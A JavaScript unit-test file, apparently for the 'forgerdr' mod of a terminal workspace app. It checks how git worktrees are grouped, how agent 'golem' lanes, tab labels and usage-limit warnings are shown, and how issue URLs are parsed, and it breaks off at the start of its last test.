// The forgerdr mod's pure logic, which imports neither herdr nor gpui-kit, under Node's own runner. Node is not herdr's
// runtime: herdr-app check and the gallery cover that.
// Run: node --test test/herdr-mod.test.mjs
import { deepStrictEqual, fail, ok, strictEqual } from "node:assert";
import { execFileSync } from "node:child_process";
import {
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  rmSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { test } from "node:test";
import {
  CARD_STATUS,
  cellWords,
  FLOW_CELL,
  floorCounts,
  floorMood,
  floorOf,
  MANUAL_CELLS,
  PIPELINE,
  portOf,
  progressOf,
  statusOf,
  stripOf,
  tasksOf,
  UNDERSTANDING_GATES,
} from "../herdr/mods/forgerdr/floor.js";
import {
  crackedOf,
  forgeMood,
  forgeMoves,
  forgeState,
  forgeTree,
  groupForges,
  knownGit,
  lanesSpacesOf,
  lookKeyOf,
  mainCheckoutOf,
  newlyCracked,
  placeNamesOf,
  spaceAt,
} from "../herdr/mods/forgerdr/forges.js";
import {
  keyCaps,
  keyLabel,
  primaryKeys,
} from "../herdr/mods/forgerdr/format.js";
import {
  brotherOf,
  GNOME_PART,
  gnomeLookOf,
  hatColourOf,
  nameOf,
  PART_OPTIONS,
  rerolled,
  turnPart,
} from "../herdr/mods/forgerdr/identity.js";
import {
  aboveOf,
  answersOf,
  approvable,
  armed,
  armingIn,
  cardsOf,
  chooseOther,
  choosePick,
  countsOf,
  denyAnswer,
  discussAnswer,
  FILTER,
  FILTER_ORDER,
  headingOf,
  INBOX_KIND,
  MARK,
  markedAt,
  markOf,
  openCardOf,
  openedNow,
  originOf,
  PLAN_MODE,
  permissionAnswer,
  pickOption,
  planAnswer,
  questionAnswer,
  quietAfter,
  quietNow,
  reviewAskOf,
  reviewTabOf,
  sessionButtonsOf,
  shownIn,
  stampsCard,
  stampTop,
  summaryOf,
  TO_SESSION,
  viewTabOf,
  waitedFor,
} from "../herdr/mods/forgerdr/inbox.js";
import {
  byUrgency,
  elapsed,
  forgeLanes,
  golemStatus,
  lanesHeight,
  lanesOf,
  orphanedReviews,
  spaceOfTerminal,
  withParkedAgents,
} from "../herdr/mods/forgerdr/lanes.js";
import { appendLine, LOG, logLine } from "../herdr/mods/forgerdr/log.js";
import {
  actionLabel,
  commandRows,
  filterRows,
  keyRows,
  MANUAL_SECTION,
} from "../herdr/mods/forgerdr/manual.js";
import {
  backlogOf,
  backlogTyped,
  MODE,
  modeKind,
  modeLabel,
  shortLabel,
} from "../herdr/mods/forgerdr/modes.js";
import { rewrite, serially } from "../herdr/mods/forgerdr/rewrite.js";
import {
  folderLabel,
  PANEL_MAXIMIZED,
  paneLabel,
  programKind,
  SIDE_PANEL,
  specialTabLook,
  tabLabel,
  wantsMaximized,
} from "../herdr/mods/forgerdr/sessions.js";
import {
  headerSkills,
  SKILLS,
  sameSkills,
  skillsLabel,
  skillsMenuSize,
  skillsOf,
} from "../herdr/mods/forgerdr/skills.js";
import {
  belongsTo,
  changeRows,
  checkoutName,
  checkoutsOf,
  fieldsAfter,
  fieldsText,
  ideaLaunches,
  itemsOf,
  launchPlace,
  linesOf,
  linkOf,
  openspecInitLabel,
  openspecInitLine,
  openspecNoteLines,
  openspecRepos,
  pickedCheckout,
  reviewRows,
  securityLaunches,
  securityRows,
  splitField,
  startLaunches,
  titleOf,
  workRows,
} from "../herdr/mods/forgerdr/start.js";
import {
  scrollTarget,
  stripState,
  wheeled,
} from "../herdr/mods/forgerdr/strip.js";
import {
  CHECK,
  checkDue,
  checkFound,
  newerVersion,
  PIECE_DETAIL,
  PIECE_NAME,
  PIECE_RESULT,
  parseUpdate,
  phaseOf,
  pieceName,
  piecesSummary,
  UPDATE_PHASE,
} from "../herdr/mods/forgerdr/update.js";
import {
  bandOf,
  clockOf,
  fillLevel,
  historyBars,
  keptWarnings,
  resetsIn,
  runningWindows,
  warningsDue,
} from "../herdr/mods/forgerdr/usage.js";
import {
  closingPanes,
  folderOf,
  golemsAtWork,
  itemArg,
  spacesOn,
  stillRemovable,
  terminalsIn,
  worktreeArgs,
} from "../herdr/mods/forgerdr/worktrees.js";

test("a key binding reads as its keycaps", () => {
  strictEqual(keyLabel("cmd-shift-p"), "⌘⇧P");
  strictEqual(keyLabel("ctrl-alt-t"), "⌃⌥T");
  strictEqual(keyLabel("k"), "K");
});

test("a forge keeps its hat colour, and forges spread over the six", () => {
  strictEqual(hatColourOf("/work/acme-shop"), hatColourOf("/work/acme-shop"));
  const colours = new Set(
    ["/a", "/b", "/c", "/d", "/e", "/f", "/g", "/h", "/i", "/j"].map(
      hatColourOf,
    ),
  );
  strictEqual(colours.size > 1, true);
  for (const colour of colours)
    strictEqual(
      ["crimson", "forest", "indigo", "ochre", "teal", "plum"].includes(colour),
      true,
    );
});

test("a golem waiting on the human wins the forge's badge", () => {
  deepStrictEqual(
    forgeState([
      { status: "working" },
      { status: "blocked" },
      { status: "done" },
    ]),
    {
      badge: { content: "!", tone: "needs" },
      mood: "needs",
    },
  );
});

test("golems at work are counted, then a finished one shows", () => {
  deepStrictEqual(
    forgeState([
      { status: "working" },
      { status: "working" },
      { status: "done" },
    ]),
    {
      badge: { content: "2", tone: "working" },
      mood: "working",
    },
  );
  deepStrictEqual(forgeState([{ status: "done" }, { status: "idle" }]), {
    badge: { content: "✓", tone: "done" },
    mood: "done",
  });
});

test("a forge with nothing going on has no badge", () => {
  deepStrictEqual(forgeState([]), { badge: undefined, mood: "asleep" });
  deepStrictEqual(forgeState([{ status: "idle" }]), {
    badge: undefined,
    mood: "idle",
  });
});

test("a row that fits shows no arrows", () => {
  const state = stripState([100, 100, 40], 300, 0);
  strictEqual(state.overflows, false);
  strictEqual(scrollTarget(state, "left"), null);
  strictEqual(scrollTarget(state, "right"), null);
});

test("an overflowing row brings in the next hidden tab on each side", () => {
  // Tabs at 0-100, 100-200, 200-300, 300-400; the strip shows 150 px from 120.
  const state = stripState([100, 100, 100, 100], 150, 120);
  strictEqual(state.overflows, true);
  strictEqual(scrollTarget(state, "left"), 1);
  strictEqual(scrollTarget(state, "right"), 2);
  strictEqual(state.after(2), 150);
  strictEqual(state.after(0), 0);
  strictEqual(state.after(1), 100);
});

test("the scroll never leaves the row's bounds", () => {
  const state = stripState([100, 100, 100], 150, 900);
  strictEqual(state.position, 150);
  strictEqual(state.clamp(-40), 0);
  strictEqual(scrollTarget(state, "right"), null);
});

test("the wheel scrolls the row sideways, a vertical wheel too, within its bounds", () => {
  const state = stripState([100, 100, 100, 100], 150, 120);
  strictEqual(wheeled(state, { x: -30, y: 0 }), 150);
  strictEqual(wheeled(state, { x: 0, y: -30 }), 150);
  strictEqual(wheeled(state, { x: 20, y: -500 }), 100);
  strictEqual(wheeled(state, { x: 0, y: 900 }), 0);
});

test("a forge keeps its brother, and brothers spread", () => {
  strictEqual(brotherOf("/work/acme-shop"), brotherOf("/work/acme-shop"));
  strictEqual(brotherOf("/work/acme-shop").startsWith("Brother "), true);
  strictEqual(
    new Set(["/a", "/b", "/c", "/d", "/e", "/f"].map(brotherOf)).size > 1,
    true,
  );
});

test("spaces of one repository make one forge, its main checkout first", () => {
  const space = (id) => ({ id, name: id });
  const git = {
    api: {
      ahead: 0,
      behind: 0,
      branch: "main",
      linked: false,
      repo: "/w/api/.git",
    },
    login: {
      ahead: 1,
      behind: 0,
      branch: "feature/#42-login",
      linked: true,
      repo: "/w/api/.git",
    },
    notes: null,
  };
  const forges = groupForges(
    [space("login"), space("notes"), space("api")],
    git,
  );
  deepStrictEqual(
    forges.map((forge) => [
      forge.key,
      forge.main.id,
      forge.spaces.map((s) => s.id),
    ]),
    [
      ["/w/api/.git", "api", ["api", "login"]],
      ["space:notes", "notes", ["notes"]],
    ],
  );
});

// A parent folder with two repositories: its own space, api's main checkout and one of its worktrees (which lives
// outside the folder), a space inside that worktree's submodule, and web with nothing open.
const manyRepos = () => {
  const space = (id) => ({ id, name: id });
  const place = (top, repo, branch, linked) => ({
    ahead: 0,
    behind: 0,
    branch,
    linked,
    repo,
    top,
  });
  return {
    folders: {
      shop: { repos: ["/w/shop/api", "/w/shop/web"], root: "/w/shop" },
    },
    git: {
      api: place("/w/shop/api", "/w/shop/api/.git", "main", false),
      core: place(
        "/trees/api/login/src/core",
        "/w/shop/api/.git/worktrees/login/modules/src/core",
        "(detached)",
        true,
      ),
      login: place("/trees/api/login", "/w/shop/api/.git", "login", true),
      notes: null,
      shop: null,
    },
    spaces: ["login", "core", "notes", "api", "shop"].map(space),
  };
};

test("a parent folder and the spaces of its repositories make one forge, the folder first", () => {
  const { folders, git, spaces } = manyRepos();
  deepStrictEqual(
    groupForges(spaces, git, folders).map((forge) => [
      forge.key,
      forge.main.id,
      forge.spaces.map((s) => s.id),
    ]),
    [
      ["/w/shop", "shop", ["shop", "api", "login", "core"]],
      ["space:notes", "notes", ["notes"]],
    ],
  );
  // Until the folder is open, its repository is a forge of its own, its submodule's space with it.
  deepStrictEqual(
    groupForges(
      spaces.filter((s) => s.id !== "shop"),
      git,
      folders,
    ).map((forge) => [forge.key, forge.spaces.map((s) => s.id)]),
    [
      ["/w/shop/api/.git", ["api", "login", "core"]],
      ["space:notes", ["notes"]],
    ],
  );
});

test("the folder picked for a new forge finds the space open there, by its checkout, folder or terminal, on this machine", () => {
  const { folders, git, spaces } = manyRepos();
  const here = spaces.map((space) => ({ ...space, machine: null }));
  const place = (space) => (space.id === "notes" ? "/w/notes/" : "/elsewhere");
  const at = (folder, list = here) =>
    spaceAt(folder, list, git, folders, place)?.id ?? null;
  deepStrictEqual(
    [
      at("/w/shop/api"),
      at("/trees/api/login/"),
      at("/w/shop"),
      at("/w/notes"),
      at("/w/shop/web"),
      at("/w"),
    ],
    ["api", "login", "shop", "notes", null, null],
  );
  const remote = here.map((space) =>
    space.id === "api" ? { ...space, machine: "build-box" } : space,
  );
  strictEqual(at("/w/shop/api", remote), null);
});

test("a forge's tree: the folder, each repository with its checkouts, a submodule under its checkout", () => {
  const { folders, git, spaces } = manyRepos();
  const [forge] = groupForges(spaces, git, folders);
  const tree = forgeTree(forge, git, folders);
  deepStrictEqual(
    tree.roots.map((s) => s.id),
    ["shop"],
  );
  deepStrictEqual(
    tree.repos.map((repo) => [
      repo.path,
      repo.name,
      repo.checkouts.map((checkout) => [
        checkout.space.id,
        checkout.submodules.map((sub) => [sub.space.id, sub.name]),
      ]),
      repo.orphans.map((sub) => [sub.space.id, sub.name]),
    ]),
    [
      [
        "/w/shop/api",
        "api",
        [
          ["api", []],
          ["login", [["core", "src/core"]]],
        ],
        [],
      ],
      ["/w/shop/web", "web", [], []],
    ],
  );
  // A forge of one repository is that repository alone, a submodule whose checkout is not open hanging from it.
  const [alone] = groupForges(
    spaces.filter((s) => ["api", "core"].includes(s.id)),
    git,
    {},
  );
  const lone = forgeTree(alone, git);
  deepStrictEqual(lone.roots, []);
  deepStrictEqual(
    lone.repos.map((repo) => [
      repo.path,
      repo.checkouts.map((checkout) => checkout.space.id),
      repo.orphans.map((sub) => [sub.space.id, sub.name]),
    ]),
    [["/w/shop/api", ["api"], [["core", "core"]]]],
  );
  // A space outside git is its own root, with no repository.
  const [, notes] = groupForges(spaces, git, folders);
  deepStrictEqual(
    [
      forgeTree(notes, git, folders).roots.map((s) => s.id),
      forgeTree(notes, git, folders).repos,
    ],
    [["notes"], []],
  );
});

test("where a repository's own sessions start: its main checkout, of the repository the shown space is of", () => {
  const { folders, git, spaces } = manyRepos();
  const [forge] = groupForges(spaces, git, folders);
  // In a parent folder, the repository of the checkout shown, in its main checkout's space; a submodule's, its holder's.
  deepStrictEqual(mainCheckoutOf(forge, "login", git), {
    folder: "/w/shop/api",
    space: "api",
  });
  deepStrictEqual(mainCheckoutOf(forge, "core", git), {
    folder: "/w/shop/api",
    space: "api",
  });
  // The folder itself is in no repository: where it is, in its own space.
  deepStrictEqual(mainCheckoutOf(forge, "shop", git), {
    folder: "",
    space: "shop",
  });
  // A main checkout that is not open: its folder, in the space shown.
  const [closed] = groupForges(
    spaces.filter((s) => s.id !== "api"),
    git,
    folders,
  );
  deepStrictEqual(mainCheckoutOf(closed, "login", git), {
    folder: "/w/shop/api",
    space: "login",
  });
  // A forge of one repository, as before.
  const [alone] = groupForges(
    spaces.filter((s) => ["api", "login"].includes(s.id)),
    git,
    {},
  );
  deepStrictEqual(mainCheckoutOf(alone, "login", git), {
    folder: "/w/shop/api",
    space: "api",
  });
});

test("whose golems the lanes show: a parent folder's forge whole, any other forge the space shown alone", () => {
  const { folders, git, spaces } = manyRepos();
  const shown = (id) => spaces.map((s) => ({ ...s, active: s.id === id }));
  // Anywhere in a parent folder's forge: the folder, its repositories' checkouts, their worktrees and submodules.
  deepStrictEqual(lanesSpacesOf(shown("login"), git, folders), [
    "shop",
    "api",
    "login",
    "core",
  ]);
  deepStrictEqual(lanesSpacesOf(shown("shop"), git, folders), [
    "shop",
    "api",
    "login",
    "core",
  ]);
  // Each lane is told by where its session is: its repository's name, the folder's for a session of the folder.
  deepStrictEqual(placeNamesOf(spaces, git), {
    api: "api",
    core: "api",
    login: "api",
    notes: "notes",
    shop: "shop",
  });
  // A forge of one repository, or a space outside git: the space shown.
  deepStrictEqual(
    lanesSpacesOf(
      shown("login").filter((s) => s.id !== "shop"),
      git,
      folders,
    ),
    ["login"],
  );
  deepStrictEqual(lanesSpacesOf(shown("notes"), git, folders), ["notes"]);
  deepStrictEqual(lanesSpacesOf(shown("none"), git, folders), []);
});

test("Start work on a parent folder takes the issues of any of its repositories", () => {
  const way = { dev: true, flow: "auto", where: "worktrees" };
  // A parent folder has no origin; forge-start.sh info names the origin of each repository it holds.
  const folder = {
    backlog: "",
    mode: "github",
    provider: "none",
    repos: [
      { project: "acme/shop-api", provider: "github", repo: "shop-api" },
      { project: "acme/shop-web", provider: "github", repo: "shop-web" },
      { project: "acme/tools", provider: "gitlab", repo: "tools" },
    ],
  };
  deepStrictEqual(
    workRows(
      [
        "https://github.com/acme/shop-api/issues/12",
        "https://github.com/acme/shop-web/issues/7",
        "https://github.com/other/thing/issues/1",
        "#3",
      ].join("\n"),
      folder,
      way,
    ).map(
      (row) =>
        `${row.kind}:${row.label}:${row.kind === "skip" ? row.action : ""}`,
    ),
    [
      "item:shop-api#12:",
      "item:shop-web#7:",
      "skip:thing#1:another repository: start it from its forge",
      "skip:#3:a number needs the forge's backlog: name it in Forge mode, or paste the URL",
    ],
  );
  // On Azure DevOps the repositories of the folder change nothing: any work item, an id completed with the backlog.
  deepStrictEqual(
    workRows(
      "1234\nhttps://dev.azure.com/boardhost/Planning/_workitems/edit/99",
      {
        ...folder,
        backlog: "https://dev.azure.com/boardhost/Planning",
        mode: "azure",
        repos: [
          {
            org: "https://dev.azure.com/codehost",
            provider: "azure",
            repo: "back",
          },
        ],
      },
      way,
    ).map((row) => `${row.kind}:${row.label}`),
    ["item:AB#1234", "item:AB#99"],
  );
  // With a backlog named, a number is an issue of it, and the repositories' own issues still start.
  deepStrictEqual(
    workRows(
      "#3\nhttps://github.com/acme/shop-web/issues/7",
      { ...folder, backlog: "https://github.com/acme/shop-api" },
      way,
    ).map((row) => `${row.kind}:${row.label}`),
    ["item:shop-api#3", "item:shop-web#7"],
  );
});

test("a forge's gnome's mood, with its golems", () => {
  const agents = [
    { status: "working" },
    { status: "working" },
    { status: "blocked" },
    { status: "idle" },
  ];
  strictEqual(forgeMood(agents), "needs you · 4 golems");
  strictEqual(forgeMood([{ status: "idle" }]), "idle · 1 golem");
});

test("a forge dragged onto another moves as one block, each move counting the ones before it", () => {
  // Spaces in the app's order: a's worktree sits apart from its main checkout.
  const order = ["a", "b", "a2", "c"];
  const forge = (key, ...ids) => ({
    key,
    main: { id: ids[0] },
    spaces: ids.map((id) => ({ id })),
  });
  const forges = [forge("A", "a", "a2"), forge("B", "b"), forge("C", "c")];
  const apply = (moves) =>
    moves.reduce((ids, { id, index }) => {
      const rest = ids.filter((other) => other !== id);
      return rest.toSpliced(index - 1, 0, id);
    }, order);
  deepStrictEqual(apply(forgeMoves(order, forges, "A", "C")), [
    "b",
    "c",
    "a",
    "a2",
  ]);
  deepStrictEqual(apply(forgeMoves(order, forges, "C", "A")), [
    "c",
    "a",
    "a2",
    "b",
  ]);
  deepStrictEqual(apply(forgeMoves(order, forges, "B", "B")), order);
  deepStrictEqual(forgeMoves(order, forges, "A", "missing"), []);
});

test("a forge looks the same whichever of its spaces is open", () => {
  // Its repository, whichever checkout is open.
  const main = { id: "sp7" };
  strictEqual(lookKeyOf({ key: "/w/api/.git", main }), "/w/api");
  strictEqual(
    lookKeyOf({ key: "dev-box:/w/api/.git", main }),
    "dev-box:/w/api",
  );
  // Outside git, its space: the folder the app gives a space is where its new terminals start, not where it is.
  strictEqual(lookKeyOf({ key: "space:sp7", main }), "space:sp7");
  // A parent folder of repositories keeps the gnome its space had before it held them: its space's, not its path's.
  strictEqual(lookKeyOf({ key: "/w/shop", main }), "space:sp7");
});

test("what git said of each space lasts until git is asked again", () => {
  const api = {
    ahead: 0,
    behind: 0,
    branch: "main",
    linked: false,
    repo: "/w/api/.git",
  };
  const login = { ...api, branch: "login", linked: true };
  // A space asked now takes the answer, null outside git; one not asked yet keeps the last; a new one waits.
  deepStrictEqual(
    knownGit(
      ["sp1", "sp2", "sp3", "sp4"],
      new Map([
        ["sp1", login],
        ["sp2", null],
      ]),
      { gone: api, sp1: api, sp2: api, sp3: api },
    ),
    { sp1: login, sp2: null, sp3: api },
  );
  // Before the app has its spaces, nothing is forgotten.
  deepStrictEqual(knownGit([], new Map(), { sp1: api }), { sp1: api });
});

const CLAUDE = {
  agent: true,
  key: "claude",
  name: "Claude Code",
  shell: false,
};
const ZSH = { agent: false, key: "shell", name: "zsh", shell: true };
const VITE = { agent: false, key: "program", name: "node", shell: false };

test("a tab the app named follows its agent's live title; one the human named stays", () => {
  const lead = { program: CLAUDE, terminal: "t5", title: "✳ herdr v2 ui" };
  strictEqual(tabLabel({ name: "1", named: false }, lead), "herdr v2 ui");
  strictEqual(
    tabLabel({ name: "Claude Code", named: true }, lead),
    "herdr v2 ui",
  );
  strictEqual(tabLabel({ name: "review", named: true }, lead), "review");
  // A title that is only a path, an address or the program says nothing.
  strictEqual(
    tabLabel({ name: "1", named: false }, { ...lead, title: "~/projects/api" }),
    "Claude Code",
  );
  strictEqual(
    tabLabel({ name: "1", named: false }, { ...lead, title: "me@host" }),
    "Claude Code",
  );
  strictEqual(
    tabLabel(
      { name: "1", named: false },
      { program: ZSH, terminal: "t1", title: "vim" },
    ),
    "zsh",
  );
  strictEqual(tabLabel({ name: "1", named: false }, undefined), "Terminal");
});

test("a pane is named for its agent, its shell or its program", () => {
  strictEqual(
    paneLabel({ program: CLAUDE, terminal: "t5", title: "⠂ claude · main" }),
    "claude · main",
  );
  strictEqual(
    paneLabel({ program: CLAUDE, terminal: "t5", title: "t5" }),
    "Claude Code",
  );
  strictEqual(
    paneLabel({ program: ZSH, terminal: "t1", title: "~/api" }),
    "zsh",
  );
  strictEqual(
    paneLabel({ program: VITE, terminal: "t2", title: "pnpm dev" }),
    "pnpm dev",
  );
  strictEqual(
    [CLAUDE, ZSH, VITE, undefined].map(programKind).join(" "),
    "agent shell program shell",
  );
});

const VIEW_TERMINALS = [
  {
    address: "t1",
    labels: { "forge.review": "security", "forge.view": "tb-9" },
  },
  { address: "t2", labels: { "forge.review": "other", "forge.tab": "tb-7" } },
  {
    address: "t3",
    labels: {
      "forge.review": "own",
      "forge.state": "cracked",
      "forge.tab": "tb-5",
    },
  },
];

// Each view's tab holds its view alone, a mod pane; the sessions' own panes are in a tab of their own.
const VIEW_PANES = [
  { tab: "tb-9", terminal: null },
  { tab: "tb-7", terminal: null },
  { tab: "tb-5", terminal: null },
  { tab: "tb-1", terminal: "t1" },
];

test("a tab holding a special session's view alone looks like the view: its icon, its session's status, failed while cracked", () => {
  const agents = [
    { address: "t1", status: "blocked" },
    { address: "t2", status: "working" },
    { address: "t3", status: "working" },
  ];
  deepStrictEqual(specialTabLook("tb-9", VIEW_PANES, VIEW_TERMINALS, agents), {
    icon: "shield",
    status: "blocked",
  });
  deepStrictEqual(specialTabLook("tb-7", VIEW_PANES, VIEW_TERMINALS, agents), {
    icon: "pull-request",
    status: "working",
  });
  deepStrictEqual(specialTabLook("tb-5", VIEW_PANES, VIEW_TERMINALS, agents), {
    icon: "pull-request",
    status: "failed",
  });
});

test("a side panel takes the panes' place as the human last said for it, the IDE and Git from the start and Changes not; no other ever", () => {
  ok(Object.isFrozen(SIDE_PANEL));
  ok(Object.isFrozen(PANEL_MAXIMIZED));
  deepStrictEqual(SIDE_PANEL, { changes: "changes", git: "git", ide: "files" });
  const nothing = () => undefined;
  strictEqual(wantsMaximized(SIDE_PANEL.ide, nothing), true);
  strictEqual(wantsMaximized(SIDE_PANEL.git, nothing), true);
  strictEqual(wantsMaximized(SIDE_PANEL.changes, nothing), false);
  strictEqual(
    wantsMaximized(SIDE_PANEL.git, (key) =>
      key === "forgerdr.git.maximized" ? false : undefined,
    ),
    false,
  );
  /** @param {Record<string, unknown>} kept */
  const from = (kept) => (key) => kept[key];
  const said = from({
    "forgerdr.changes.maximized": true,
    "forgerdr.ide.maximized": false,
  });
  strictEqual(wantsMaximized(SIDE_PANEL.ide, said), false);
  strictEqual(wantsMaximized(SIDE_PANEL.changes, said), true);
  strictEqual(
    wantsMaximized(
      SIDE_PANEL.changes,
      from({ "forgerdr.ide.maximized": true }),
    ),
    false,
  );
  strictEqual(
    wantsMaximized(
      SIDE_PANEL.ide,
      from({ "forgerdr.changes.maximized": false }),
    ),
    true,
  );
  strictEqual(
    wantsMaximized(SIDE_PANEL.ide, () => "no"),
    true,
  );
  strictEqual(
    wantsMaximized(null, () => true),
    false,
  );
  strictEqual(
    wantsMaximized("inbox", () => true),
    false,
  );
  strictEqual(
    wantsMaximized("toString", () => true),
    false,
  );
});

test("a special session herdr no longer lists as an agent gives its view's tab no status, cracked or not", () => {
  deepStrictEqual(specialTabLook("tb-9", VIEW_PANES, VIEW_TERMINALS, []), {
    icon: "shield",
    status: null,
  });
  deepStrictEqual(specialTabLook("tb-5", VIEW_PANES, VIEW_TERMINALS, []), {
    icon: "pull-request",
    status: null,
  });
});

test("a special session's view with a terminal beside it in its tab gives no special look", () => {
  const beside = [...VIEW_PANES, { tab: "tb-9", terminal: "t6" }];
  strictEqual(
    specialTabLook("tb-9", beside, VIEW_TERMINALS, [
      { address: "t1", status: "blocked" },
    ]),
    null,
  );
});

test("a folder under home reads with ~", () => {
  strictEqual(
    folderLabel("/Users/me/projects/api", "/Users/me"),
    "~/projects/api",
  );
  strictEqual(folderLabel("/Users/me", "/Users/me"), "~");
  strictEqual(folderLabel("/Users/meg", "/Users/me"), "/Users/meg");
  strictEqual(folderLabel(null, "/Users/me"), "");
});

test("a window not sent or past its reset is hidden, not shown at 0 %", () => {
  const snapshot = {
    at: 1000,
    windows: {
      five_hour: { resets_at: 900, used: 62 },
      seven_day: { resets_at: 5000, used: 41 },
    },
  };
  deepStrictEqual(Object.keys(runningWindows(snapshot, 1000)), ["seven_day"]);
  deepStrictEqual(runningWindows(null, 1000), {});
});

test("a reset reads in days, hours and minutes", () => {
  strictEqual(resetsIn(1000 + 72 * 60, 1000), "1h 12m");
  strictEqual(resetsIn(1000 + (3 * 1440 + 4 * 60 + 5) * 60, 1000), "3d 4h");
  strictEqual(resetsIn(1000 + 12 * 60 + 30, 1000), "12m");
  strictEqual(resetsIn(1010, 1000), "<1m");
});

test("the heat turns at 80 % and 95 %, and each warning is told once a period", () => {
  deepStrictEqual([79.9, 80, 94, 95, 100].map(bandOf), [
    "heat",
    "warn",
    "warn",
    "danger",
    "danger",
  ]);
  const windows = {
    five_hour: { resets_at: 5000, used: 96 },
    seven_day: { resets_at: 9000, used: 50 },
  };
  const due = warningsDue(windows, []);
  deepStrictEqual(
    due.map((w) => w.key),
    ["five_hour:5000:80", "five_hour:5000:95"],
  );
  deepStrictEqual(
    warningsDue(windows, ["five_hour:5000:80"]).map((w) => w.threshold),
    [95],
  );
  deepStrictEqual(
    keptWarnings(["five_hour:5000:80", "five_hour:900:95"], 1000),
    ["five_hour:5000:80"],
  );
});

test("a reset reads on the local clock", () => {
  // 19 November 2026 was a Thursday.
  strictEqual(
    clockOf(new Date(2026, 10, 19, 1, 0).getTime() / 1000),
    "Thu 01:00",
  );
  strictEqual(
    clockOf(new Date(2026, 10, 22, 19, 5).getTime() / 1000),
    "Sun 19:05",
  );
});

test("a window's history is the rise in use within each stretch of its period", () => {
  const resets = 100_000;
  const start = resets - 5 * 3600;
  const half = 1800;
  const samples = [
    { at: start - 60, five_hour: 90 }, // the period before: left out
    { at: start + 60, five_hour: 2 },
    { at: start + half + 60, five_hour: 10 },
    { at: start + half + 600, five_hour: 12 },
    { at: start + 3 * half + 60, five_hour: 20, seven_day: 40 },
  ];
  deepStrictEqual(
    historyBars(samples, "five_hour", { resets_at: resets, used: 20 }),
    [2, 10, 0, 8, 0, 0, 0, 0, 0, 0],
  );
  // Seen only from the third stretch on: what came before is where it starts, not a bar.
  const late = [
    { at: start + 2 * half + 60, five_hour: 28 },
    { at: start + 3 * half + 60, five_hour: 31 },
  ];
  deepStrictEqual(
    historyBars(late, "five_hour", { resets_at: resets, used: 31 }),
    [0, 0, 0, 3, 0, 0, 0, 0, 0, 0],
  );
});

test("after an early reset a window's history rises again from the lower number", () => {
  const day = 24 * 3600;
  const resets = 1_000_000;
  const start = resets - 7 * day;
  const samples = [0, 60, 99, 12, 40, 70].map((used, index) => ({
    at: start + index * day + 60,
    seven_day: used,
  }));
  deepStrictEqual(
    historyBars(samples, "seven_day", { resets_at: resets, used: 70 }),
    [0, 60, 39, 0, 28, 30, 0],
  );
});

test("a golem's crucible fills a level a quarter of its context, half on a clay one", () => {
  deepStrictEqual(
    [0, 1, 25, 26, 50, 75, 76, 100, 130].map((p) => fillLevel(p, 4)),
    [0, 1, 1, 2, 2, 3, 4, 4, 4],
  );
  deepStrictEqual(
    [0, 30, 50, 51, 100].map((p) => fillLevel(p, 2)),
    [0, 1, 1, 2, 2],
  );
});

test("a session's lanes are its agents in their own terminals, then its subagents inside it", () => {
  const terminals = [
    {
      address: "t5",
      records: { a1: { state: "working", title: "explore" } },
      status: "working",
      title: "claude · main",
    },
    {
      address: "t8",
      created_ms: 1000,
      parent: "t5",
      report: { msg: 'Grep("snapshot")' },
      status: "working",
      title: "review",
    },
    {
      address: "t9",
      created_ms: 2000,
      labels: { "forge.parent": "t5", "forge.state": "cracked" },
      parent: null,
      status: "idle",
      status_ms: 9000,
      title: "resize",
    },
    { address: "t3", status: "idle", title: "elsewhere" },
  ];
  const lanes = lanesOf(
    terminals[0],
    terminals,
    { t8: { used: 40 } },
    { "t5/a1": 500 },
  );
  deepStrictEqual(
    lanes.map((l) => [
      l.id,
      l.name,
      l.status,
      l.context,
      l.since,
      l.until,
      l.activity,
    ]),
    [
      ["t8", "review", "working", 40, 1000, undefined, 'Grep("snapshot")'],
      ["t9", "resize", "cracked", undefined, 2000, 9000, ""],
      ["t5/a1", "explore", "working", undefined, 500, undefined, ""],
    ],
  );
  strictEqual(golemStatus({ address: "t1" }), "idle");
});

test("a lane's time reads in minutes and seconds, then hours", () => {
  strictEqual(elapsed(0, 72_000), "1m 12s");
  strictEqual(elapsed(0, 55_000), "0m 55s");
  strictEqual(elapsed(0, 3_780_000), "1h 3m");
  strictEqual(elapsed(undefined, 1000), "");
});

test("a space's lanes gather every session's golems, wherever their panes are, the most urgent first", () => {
  const terminals = [
    {
      address: "t5",
      labels: { "herdr.space": "sp1" },
      records: { a1: { state: "working", title: "explore" } },
      title: "main",
    },
    { address: "t6", labels: { "herdr.space": "sp1" }, title: "other session" },
    {
      address: "t8",
      created_ms: 100,
      labels: { "forge.parent": "t5", "herdr.space": "sp1" },
      status: "done",
      title: "review",
    },
    {
      address: "t9",
      created_ms: 200,
      labels: { "forge.parent": "t6" },
      status: "blocked",
      title: "asks",
    },
    {
      address: "t10",
      created_ms: 300,
      labels: { "forge.parent": "t8" },
      status: "working",
      title: "nested",
    },
    {
      address: "t11",
      labels: { "forge.parent": "t5" },
      state: "finished",
      status: "done",
      title: "gone",
    },
    { address: "t20", labels: { "herdr.space": "sp2" }, title: "elsewhere" },
    {
      address: "t21",
      labels: { "forge.parent": "t20" },
      status: "working",
      title: "not here",
    },
  ];
  deepStrictEqual(
    forgeLanes(["sp1"], terminals, {}, { "t5/a1": 50 }).map(
      (lane) => `${lane.name}:${lane.status}`,
    ),
    ["asks:blocked", "nested:working", "explore:working", "review:done"],
  );
  deepStrictEqual(forgeLanes(["sp3"], terminals, {}, {}), []);
  // The lanes of several spaces (a parent folder's forge): every one's golems together, the most urgent first.
  deepStrictEqual(
    forgeLanes(["sp1", "sp2"], terminals, {}, { "t5/a1": 50 }).map(
      (lane) => `${lane.name}:${lane.status}@${lane.space}`,
    ),
    [
      "asks:blocked@sp1",
      "nested:working@sp1",
      "explore:working@sp1",
      "not here:working@sp2",
      "review:done@sp1",
    ],
  );
  deepStrictEqual(
    byUrgency([
      { id: "a", since: 1, status: "done" },
      { id: "b", since: 2, status: "cracked" },
      { id: "c", since: 3, status: "working" },
      { id: "d", since: 4, status: "working" },
    ]).map((lane) => lane.id),
    ["b", "d", "c", "a"],
  );
});

test("folded, the lanes are one line; unfolded, a head and a row a lane up to five", () => {
  strictEqual(lanesHeight(3, false), 36);
  strictEqual(lanesHeight(0, true), 36);
  strictEqual(lanesHeight(3, true), 34 + 3 * 34 + 2);
  strictEqual(lanesHeight(9, true), 34 + 5 * 34 + 2);
});

test("the folded lanes' top line sits on the sidebar footer's: the footer is as tall as they and the status bar", () => {
